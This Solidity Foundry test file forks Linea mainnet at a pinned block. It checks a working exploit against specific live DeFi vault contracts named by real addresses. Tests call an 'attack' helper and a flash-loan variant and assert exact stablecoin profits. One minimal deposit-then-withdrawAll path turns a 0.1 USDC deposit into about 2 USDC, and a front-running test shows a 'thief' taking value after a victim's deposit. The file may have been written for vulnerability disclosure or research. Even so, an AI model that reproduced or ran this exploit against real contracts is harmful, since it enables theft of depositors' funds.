// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {EX53ClipSweepHelper} from "../src/EX53ClipSweepHelper.sol";

interface IERC20T {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IPCLT {
    function deposit(uint256) external;
    function depositPair(uint256, uint256, bool) external;
    function withdrawAll() external returns (uint256);
    function withdrawPair(uint256, bool, uint256, uint256) external returns (uint256, uint256);
    function balanceOf(address, uint256) external view returns (uint256);
    function totalSupply(uint256) external view returns (uint256);
    function compoundShareRate() external view returns (uint256);
    function getAllPendingReward() external view returns (uint256);
    function totalRewards() external view returns (uint256);
}

interface IHypT {
    function getTotalAmounts() external view returns (uint256, uint256, uint128);
    function totalSharesIssued() external view returns (uint256);
}

contract EX53ForkTest is Test {
    uint256 constant PIN = 32957423;
    address constant ATK = address(0x1234567890AbcdEF1234567890aBcdef12345678);
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    address constant HYP = 0xEEea7dD3c998aFd9f298C041E4AA8A3c41b02A6C;
    address constant SIB = 0xb9741079a300Cb3B8f324CdDB847c0d1d273a05E;

    function setUp() public {
        vm.createSelectFork("https://rpc.linea.build", PIN);
    }

    function test_LiveState() public {
        (uint256 t0, uint256 t1,) = IHypT(HYP).getTotalAmounts();
        assertEq(t0, 236070);
        assertEq(t1, 289596368);
        assertEq(IHypT(HYP).totalSharesIssued(), 288689050);
        assertEq(IERC20T(USDC).balanceOf(PCL), 0);
        assertEq(IERC20T(USDT).balanceOf(PCL), 363);
        assertEq(IPCLT(PCL).totalSupply(0), 54442512);
        assertEq(IPCLT(PCL).totalSupply(1), 222083473);
        assertEq(IPCLT(PCL).compoundShareRate(), 1054767541165228349);
        assertEq(IPCLT(PCL).getAllPendingReward(), 1834202522751340136);
        assertEq(IPCLT(PCL).totalRewards(), 84974471866377369);
    }

    function test_HelperAtomicProfit() public {
        uint256 a0 = 12_000_000;
        uint256 a1 = 481_000_000;
        deal(USDC, ATK, a0, false);
        deal(USDT, ATK, a1, false);
        vm.startPrank(ATK);
        EX53ClipSweepHelper h = new EX53ClipSweepHelper();
        IERC20T(USDC).approve(address(h), a0);
        IERC20T(USDT).approve(address(h), a1);
        uint256 g0 = gasleft();
        (uint256 o0, uint256 o1) = h.attack(a0, a1, 9_000_000);
        uint256 g1 = gasleft();
        vm.stopPrank();
        assertEq(o0, 14_138_253, "USDC out");
        assertEq(o1, 489_344_297, "USDT out");
        assertEq(o0 + o1 - a0 - a1, 10_482_550, "profit");
        assertGt(g0 - g1, 3_500_000);
    }

    function test_FlashLoanProfit() public {
        uint256 a0 = 12_000_000;
        uint256 a1 = 481_000_000;
        deal(USDC, ATK, a0, false);
        deal(USDT, ATK, a1, false);
        vm.startPrank(ATK);
        EX53ClipSweepHelper h = new EX53ClipSweepHelper();
        IERC20T(USDC).approve(address(h), a0);
        IERC20T(USDT).approve(address(h), a1);
        (uint256 o0, uint256 o1) = h.attackWithFlashLoan(a0, a1, 55_000_000, 2_455_000_000, 12_000_000);
        vm.stopPrank();
        assertEq(o0 + o1 - a0 - a1, 13_048_598, "flashloan profit");
    }

    function test_MinimalDustPath() public {
        deal(USDC, ATK, 100_000, false);
        vm.startPrank(ATK);
        IERC20T(USDC).approve(PCL, type(uint256).max);
        IPCLT(PCL).deposit(100_000);
        IPCLT(PCL).withdrawAll();
        assertEq(IERC20T(USDC).balanceOf(ATK), 2_056_471);
        vm.stopPrank();
    }

    function test_NegZeroShares() public {
        vm.prank(ATK);
        (bool ok,) = PCL.call(abi.encodeWithSignature("withdrawAll()"));
        assertFalse(ok, "zero-share withdrawAll must revert");
        assertEq(IERC20T(USDT).balanceOf(PCL), 363);
    }

    function test_NegSiblingNoProfit() public {
        deal(USDC, ATK, 100e6, false);
        vm.startPrank(ATK);
        IERC20T(USDC).approve(SIB, type(uint256).max);
        (bool okDep,) = SIB.call(abi.encodeWithSignature("deposit(uint256)", uint256(100e6)));
        assertTrue(okDep);
        (bool okWith,) = SIB.call(abi.encodeWithSignature("withdrawAll()"));
        assertTrue(okWith);
        assertEq(IERC20T(USDC).balanceOf(ATK), 99_979_992);
        vm.stopPrank();
    }

    function test_NegFrontRunBetweenTxs() public {
        address victim = address(0xBEEF);
        address thief = address(0xCAFE);
        deal(USDC, victim, 100_000, false);
        vm.startPrank(victim);
        IERC20T(USDC).approve(PCL, type(uint256).max);
        IPCLT(PCL).deposit(100_000);
        vm.stopPrank();
        assertEq(IERC20T(USDT).balanceOf(PCL), 1_955_213);
        deal(USDC, thief, 100_000, false);
        vm.startPrank(thief);
        IERC20T(USDC).approve(PCL, type(uint256).max);
        IPCLT(PCL).deposit(100_000);
        IPCLT(PCL).withdrawAll();
        vm.stopPrank();
        assertEq(IERC20T(USDC).balanceOf(thief), 2_056_473);
        assertEq(IERC20T(USDC).balanceOf(victim), 0);
    }
}
